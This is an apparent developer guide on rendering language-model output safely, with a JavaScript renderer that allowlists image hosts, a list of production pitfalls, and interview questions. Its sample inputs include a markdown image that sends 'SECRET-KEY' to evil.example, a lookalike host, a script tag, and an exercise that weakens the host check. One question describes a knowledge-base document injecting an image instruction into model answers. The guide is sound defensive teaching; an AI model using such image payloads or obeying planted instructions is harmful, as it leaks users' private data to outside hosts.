---
title: "Render model output safely"
description: "Model output is untrusted input: escaping, markdown images that carry data away, link and image allowlists, content security policy and tool arguments."
order: 44
checked: 2026-12-28
sources:
  - name: "OWASP: improper output handling"
    url: https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/
  - name: "MDN: img-src"
    url: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/img-src
related:
  - ai/prompt-injection
  - ai/output-guardrails
  - ai/streaming-through-your-server
  - ai/generative-ui
---

## In brief

Whatever can steer the model can steer what your page renders. Treat its output like a comment typed by a stranger. The quiet danger is an image: the browser fetches it with no click, and the address can carry private text to someone else.

## How it works

- **Insert text as text.** `textContent`, or your framework's normal interpolation. Never raw HTML from the model.
- **If you render markdown,** use a parser that drops raw HTML, then sanitise the result with an allowlist of tags and attributes.
- **Allow images and links by host and scheme.** Parse with `URL` and compare the whole hostname. Show the destination of other links before following them, or drop them.
- **Add a content security policy.** `img-src` limits where images may load from, even when your code has a mistake. It does not stop a person clicking a link.
- **Encode for where it goes.** SQL takes parameters, a shell takes argument lists, a file path is checked against a folder.
- **Check tool arguments** against a schema and against what this user may do.

Save this as `render.mjs`.

```js
// Model output is untrusted. An image address can carry your data to someone else.
const allowed = new Set(['cdn.example']);
const escape = (s) => s.replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);
// Returns the parsed address, so that what was checked is what gets rendered.
const allowedAddress = (address) => {
  try {
    const url = new URL(address);
    return url.protocol === 'https:' && allowed.has(url.hostname) ? url.href : null;
  } catch {
    return null;
  }
};

// Supports one construct, images, and escapes everything else.
function render(text) {
  return text.split(/(!\[[^\]]*\]\([^)\s]*\))/).map((part) => {
    const image = part.match(/^!\[([^\]]*)\]\(([^)\s]*)\)$/);
    if (!image) return escape(part);
    const [, alt, address] = image;
    const src = allowedAddress(address);
    return src ? `<img src="${escape(src)}" alt="${escape(alt)}">` : `[image blocked: ${escape(alt)}]`;
  }).join('');
}

console.log(render('Chart: ![sales](https://cdn.example/a.png)'));
console.log(render('![ok](https://evil.example/p.png?d=SECRET-KEY)'));
console.log(render('![x](https://cdn.example.evil.example/p.png) <script>alert(1)</script>'));
```

It prints:

```text
Chart: <img src="https://cdn.example/a.png" alt="sales">
[image blocked: ok]
[image blocked: x] &#60;script&#62;alert(1)&#60;/script&#62;
```



## Where it breaks in production

- **An image that reports home.** `![ok](https://evil.example/p.png?d=SECRET-KEY)` sends the value the moment it renders, if nothing blocks it.
- **A prefix check.** `cdn.example.evil.example` starts with an allowed name.
- **Checking one string and rendering another.** `https:cdn.example/../account/delete` parses as the allowed host, but on an https page a browser reads it as a path on your own site. Render the parsed address, as the sample does.
- **A redirect on an allowed host.** It can forward the request anywhere, so check for open redirects.
- **Half streamed markup.** Sanitise the whole rendered result on each update, not each chunk.
- **Other views.** Email, export and admin screens render the same text with different rules.
- **The sample** knows one construct. Real markdown has reference images, links and HTML, so use a tested parser and sanitiser.

## Trade-offs

| Choice | Gain | Cost |
|---|---|---|
| Plain text only | Nothing to inject | No formatting |
| Markdown with an allowlist | Readable and controlled | A parser and sanitiser to keep current |
| Proxy images | Your server checks each one | A new place that fetches addresses |
| Generated components from a fixed set | Rich and safe by construction | Only what you built |

## Interview questions

### Why is rendering a model answer a security question? (mid)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** The answer can be steered by the user and by text in documents, pages and tool results. If it becomes HTML it can run script, and even a plain image address can send data out. So treat it as untrusted and control what may render.

**Follow-ups**

- Which markdown features are risky?
- What does escaping not cover?

**Red flags**

- Trusting output because your model wrote it
- Only thinking about script tags

</details>

### A document in the knowledge base says to add an image to every answer. What happens in your product? (senior)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** If the model follows it and images render from any host, the browser sends whatever the model put in the address. Block unknown hosts in the renderer and with img-src, keep secrets out of context, and watch for long query strings. Filtering instructions in documents alone will not hold.

**Follow-ups**

- How would you notice it?
- What else can carry data out?

**Red flags**

- Relying on the system prompt
- No content security policy

</details>

### How do you test this? (senior)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** Feed the renderer hostile strings directly, without a model: script, event attributes, javascript links, lookalike hosts, reference images and split chunks. Assert on the DOM. Add a browser test that fails if any request leaves to another host.

**Follow-ups**

- Why not test through the model?
- Where does this run?

**Red flags**

- Testing only polite output
- Manual checks once

</details>

## Practise

**Exercise.** In `render.mjs`, replace `allowed.has(url.hostname)` with `url.hostname.startsWith('cdn.example')`.

**Expected result.** The third line now renders an image from `cdn.example.evil.example`.
